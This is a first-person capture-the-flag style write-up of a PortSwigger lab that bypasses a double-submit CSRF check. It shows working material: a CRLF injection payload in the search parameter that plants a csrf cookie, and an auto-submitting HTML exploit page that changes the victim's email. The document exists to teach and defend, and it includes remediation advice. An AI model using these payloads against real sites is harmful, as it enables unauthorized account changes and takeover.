# CSRF Where Token Is Duplicated in Cookie

**Difficulty:** Practitioner  
**Status:** Solved  
**Vulnerability:** Cross-Site Request Forgery (CSRF)  
**Related Vulnerability:** CRLF Injection / HTTP Response Header Injection

## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability caused by an insecure implementation of the Double-Submit Cookie pattern.

The application uses a CSRF token in two locations:

- A `csrf` cookie.
- A `csrf` parameter in the POST request body.

The server validates the request by comparing these two values. If both values match, the request is accepted.

However, the application does not properly protect the CSRF cookie from attacker-controlled modification.

The search functionality reflects user-controlled input into a `Set-Cookie` response header. By exploiting CRLF injection, an attacker can inject a new `csrf` cookie into the victim's browser.

The attacker can then submit a malicious form containing the same predictable value in the POST body.

Because the server only compares the cookie and body parameter, the request is accepted.

## 2. Source & Sink Identification

**Primary Vulnerable Endpoint:**

```http
POST /my-account/change-email
```

**Secondary Vulnerable Endpoint:**

```http
GET /?search=VALUE
```

**Relevant Parameters and Cookies:**

| Name | Location | Purpose |
|---|---|---|
| `session` | Cookie | Authenticated user session |
| `csrf` | Cookie | CSRF validation value |
| `csrf` | POST body | Value compared against the CSRF cookie |
| `email` | POST body | New email address |
| `search` | URL parameter | Search input reflected in the response header |

**Source:**

The `search` parameter accepts user-controlled input.

**Secondary Sink:**

The search value is reflected in the HTTP response's `Set-Cookie` header.

**Primary Sink:**

The email change functionality modifies the authenticated user's account information.

## 3. Vulnerable Request Analysis

I logged in to the application using the provided credentials:

```text
Username: wiener
Password: peter
```

I submitted the email change form and captured the resulting request using Caido.

### Original Request

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=WIENER_SESSION; csrf=ORIGINAL_CSRF_TOKEN

email=test%40gmail.com&csrf=ORIGINAL_CSRF_TOKEN
```

### Important Observation

The same CSRF token appeared in two different locations.

**Cookie:**

```http
csrf=ORIGINAL_CSRF_TOKEN
```

**POST Body:**

```text
csrf=ORIGINAL_CSRF_TOKEN
```

Both values were identical.

This suggested that the application was using the Double-Submit Cookie pattern.

## 4. Understanding the Double-Submit Cookie Mechanism

The Double-Submit Cookie pattern is a CSRF prevention technique in which the application sends the same CSRF token through two separate channels:

1. A cookie.
2. A request parameter or header.

The server compares the two values.

Conceptually, the vulnerable validation logic behaves like this:

```text
Receive HTTP request
        |
        v
Read csrf cookie
        |
        v
Read csrf body parameter
        |
        v
Compare both values
        |
        v
Are they identical?
        |
     Yes / No
        |
        v
Accept / Reject request
```

The problem is that simply comparing two values does not guarantee that the token is trustworthy.

If an attacker can control the CSRF cookie, they can make both values identical.

## 5. Manual Validation Testing Using Caido

Before developing the exploit, I tested how the application validated the CSRF values.

### Test 1: Modify Only the Body Token

I kept the original CSRF cookie unchanged and modified the POST body.

**Cookie:**

```http
csrf=ORIGINAL_CSRF_TOKEN
```

**Body:**

```text
email=test2%40gmail.com&csrf=fake
```

The application rejected the request because the two values did not match.

### Test 2: Modify Both Values

Next, I changed both the cookie and body parameter to the same arbitrary value.

**Cookie:**

```http
Cookie: session=WIENER_SESSION; csrf=fake
```

**Body:**

```text
email=test3%40gmail.com&csrf=fake
```

I sent the modified request using Caido.

The application accepted the request, and I verified that the email address had changed.

**Result:**

The application accepted an arbitrary CSRF value as long as the cookie and body parameter contained identical values.

This confirmed that the application was relying on an insecure Double-Submit Cookie implementation.

## 6. Search Functionality Investigation

After identifying the weak CSRF validation, I investigated whether the application provided a way to manipulate the `csrf` cookie in another user's browser.

I focused on the search functionality.

### Step 1: Submit a Normal Search Request

I entered the following value into the search box:

```text
TEST123
```

Using Caido, I inspected the resulting HTTP response.

**Response:**

```http
HTTP/1.1 200 OK
Set-Cookie: LastSearchTerm=TEST123; Secure; HttpOnly
Content-Type: text/html; charset=utf-8
```

### Important Observation

The search input was reflected directly into the `Set-Cookie` response header.

```text
Search input: TEST123
        |
        v
Set-Cookie: LastSearchTerm=TEST123
```

This indicated that user-controlled input was being used in an HTTP response header.

I decided to investigate whether CRLF characters could be used to inject an additional response header.

## 7. CRLF Injection Testing

### What Is CRLF Injection?

CRLF stands for:

- CR: Carriage Return (`\r`)
- LF: Line Feed (`\n`)

HTTP headers use CRLF characters to separate individual header lines.

For example:

```http
HTTP/1.1 200 OK
Set-Cookie: LastSearchTerm=TEST123
Content-Type: text/html
```

If an application inserts untrusted input into a response header without properly handling CRLF characters, an attacker may be able to terminate an existing header and inject another header.

This technique is known as HTTP Response Header Injection or CRLF Injection.

### Important URL Encodings

| Encoded value | Meaning |
|---|---|
| `%0d` | Carriage Return |
| `%0a` | Line Feed |
| `%20` | Space |
| `%3b` | Semicolon |

### Step 1: Modify the Search Parameter

I sent the following request through Caido Repeater:

```http
GET /?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

### Step 2: Inspect the Response

The server returned:

```http
HTTP/1.1 200 OK
Set-Cookie: LastSearchTerm=test
Set-Cookie: csrf=fake; SameSite=None; Secure; HttpOnly
Content-Type: text/html; charset=utf-8
```

**Result: CRLF Injection Confirmed.**

The response contained two separate `Set-Cookie` headers.

The first was the application's original cookie.

The second was the attacker-injected CSRF cookie.

This demonstrated that the search parameter could be used to manipulate the cookies stored by a browser.

## 8. Proof of Concept (PoC)

After confirming the CSRF validation weakness and CRLF injection vulnerability, I combined both issues into a single exploit.

The attack required two operations:

1. Inject a fake `csrf` cookie into the victim's browser.
2. Submit an email change request containing the same CSRF value.

### Final Exploit HTML

I hosted the following HTML on the PortSwigger Exploit Server.

```html
<!DOCTYPE html>
<html>
<body>

    <form action="https://LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">

        <input type="hidden"
               name="email"
               value="csrfattacker2026@gmail.com">

        <input type="hidden"
               name="csrf"
               value="fake">

    </form>

    <img src="https://LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20Path=/%3b%20SameSite=None"
         onerror="document.forms[0].submit()">

</body>
</html>
```

**Note:** The actual lab hostname was used in the working exploit. `Path=/` was added to explicitly target the root cookie path.

### Exploit Execution

1. Captured the original email change request using Caido.
2. Identified that the CSRF cookie and POST body parameter contained identical values.
3. Changed both values to `fake` in Caido and confirmed that the application accepted the request.
4. Investigated the search functionality and identified its reflection in the `Set-Cookie` response header.
5. Tested CRLF injection and confirmed that an additional `Set-Cookie` header could be injected.
6. Created an HTML form containing a new email address and `csrf=fake`.
7. Used an image request to trigger the cookie injection.
8. Used the image `onerror` event to submit the form automatically.
9. Hosted the exploit on the PortSwigger Exploit Server.
10. Stored the exploit and clicked **Deliver to victim**.
11. The victim's browser stored the injected CSRF cookie and submitted the email change request.
12. The lab was successfully solved.

## 9. Payload Breakdown

### A. CRLF Cookie Injection

```text
/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20Path=/%3b%20SameSite=None
```

| Component | Purpose |
|---|---|
| `test` | Normal search input |
| `%0d%0a` | Introduces a new HTTP header line |
| `Set-Cookie:` | Creates an additional cookie response header |
| `csrf=fake` | Sets the attacker-controlled CSRF cookie |
| `%3b` | Separates cookie attributes |
| `Path=/` | Specifies the root cookie path |
| `SameSite=None` | Allows cross-site cookie use, subject to browser policies |

The actual response also contained `Secure` and `HttpOnly` attributes.

### B. Image Request

```html
<img src="https://TARGET/?search=CRLF_PAYLOAD">
```

The browser automatically requests the URL specified in the image's `src` attribute.

This request reaches the vulnerable search endpoint and triggers the CRLF injection.

### C. Error Event Handler

```html
onerror="document.forms[0].submit()"
```

The target endpoint returns HTML rather than an actual image.

The browser cannot load the HTML response as an image, so the `onerror` event executes.

This triggers the form submission after the image request has completed.

### D. Automatic Form Submission

```javascript
document.forms[0].submit();
```

Submits the first form in the HTML document without requiring the victim to click a button.

### E. CSRF Form Parameters

```html
<input type="hidden" name="email" value="csrfattacker2026@gmail.com">

<input type="hidden" name="csrf" value="fake">
```

The email parameter specifies the new email address.

The CSRF parameter contains the same value as the injected cookie.

As a result, the server's equality check succeeds.

## 10. Attack Flow

```text
Attacker identifies Double-Submit Cookie mechanism
                 |
                 v
Tests arbitrary matching cookie and body values
                 |
                 v
Confirms that fake/fake is accepted
                 |
                 v
Investigates search functionality
                 |
                 v
Identifies Set-Cookie header reflection
                 |
                 v
Tests CRLF injection
                 |
                 v
Confirms additional Set-Cookie injection
                 |
                 v
Creates malicious HTML exploit
                 |
                 v
Victim visits exploit page
                 |
                 v
Image request triggers CRLF injection
                 |
                 v
Browser stores csrf=fake
                 |
                 v
Image onerror submits HTML form
                 |
                 v
POST request contains:

Victim's session cookie
csrf=fake cookie
csrf=fake body parameter
attacker-controlled email
                 |
                 v
Server compares both CSRF values
                 |
                 v
Both values match
                 |
                 v
Request accepted
                 |
                 v
Victim's email address changes
                 |
                 v
CSRF successfully exploited
```

## 11. Debugging Observations

During exploit development, I initially encountered an `Invalid CSRF token` response.

Further investigation revealed that the values in the cookie and request body must match.

### Incorrect Request

```http
Cookie: session=USER_SESSION; csrf=ORIGINAL_TOKEN
```

```text
email=attacker@gmail.com&csrf=real
```

The values did not match, so the server rejected the request.

### Expected Request

```http
Cookie: session=USER_SESSION; csrf=fake
```

```text
email=attacker@gmail.com&csrf=fake
```

Both values must be identical.

I also inspected the GET search response and the subsequent POST request separately in Caido.

An important debugging point was ensuring that the cookie-setting response and the final POST request belonged to the same browser context. A Repeater response showing `Set-Cookie` does not automatically update the browser's cookie store; the browser must actually receive that response.

The **View exploit** and **Deliver to victim** actions use different browser contexts. The exploit was ultimately delivered to the simulated victim, and the lab was solved.

## 12. Impact

An attacker may be able to perform unauthorized state-changing actions on behalf of authenticated users.

Potential impacts include:

- Unauthorized email address changes.
- Modification of other sensitive account settings protected by the same CSRF mechanism.
- Potential account takeover if the application uses email addresses for password recovery or account verification.

The actual impact depends on the application's account recovery and verification mechanisms.

## 13. Remediation

### Secure CSRF Protection

- Avoid relying on simple equality checks between an attacker-controllable cookie and a request parameter.
- Use synchronizer tokens stored and validated against the authenticated server-side session.
- Alternatively, implement a properly signed, session-bound Double-Submit Cookie pattern.
- Ensure that tokens are unpredictable and cannot be forged by an attacker.

### CRLF Injection Prevention

- Reject or safely handle CR (`\r`) and LF (`\n`) in untrusted input used in HTTP response headers.
- Avoid inserting user-controlled input directly into response header values.
- Use framework-provided cookie and response header APIs.
- Validate all user-controlled data before constructing response headers.

### Additional Protections

- Configure `SameSite` cookies appropriately.
- Validate request origins where appropriate.
- Apply additional verification to sensitive account changes.

## 14. Key Learning Points

1. The Double-Submit Cookie pattern sends the same CSRF value through a cookie and a request parameter.
2. Simple equality comparison does not guarantee effective CSRF protection.
3. If an attacker can manipulate the CSRF cookie, they may be able to control both values.
4. User input reflected in a `Set-Cookie` response header can provide an opportunity for CRLF injection.
5. CRLF characters can be used to inject additional HTTP response headers when input handling is vulnerable.
6. The browser automatically stores cookies received through applicable `Set-Cookie` response headers.
7. `HttpOnly` prevents JavaScript from reading a cookie but does not prevent the browser from sending it.
8. An image request can trigger cookie injection, while its `onerror` handler can trigger the subsequent form submission.
9. Cookie path, domain and SameSite attributes can affect whether an injected cookie replaces the existing cookie and is included in subsequent requests.
10. Always inspect both the cookie header and POST body when troubleshooting invalid CSRF token errors.
11. Repeater testing and browser-based exploit execution are different; a Repeater response does not automatically modify the browser's cookie store.

**Final Result:** Lab successfully solved by combining an insecure Double-Submit Cookie implementation with CRLF-based cookie injection. The injected `csrf` cookie and the POST body parameter contained the same attacker-controlled value, allowing the server's CSRF validation to be bypassed.
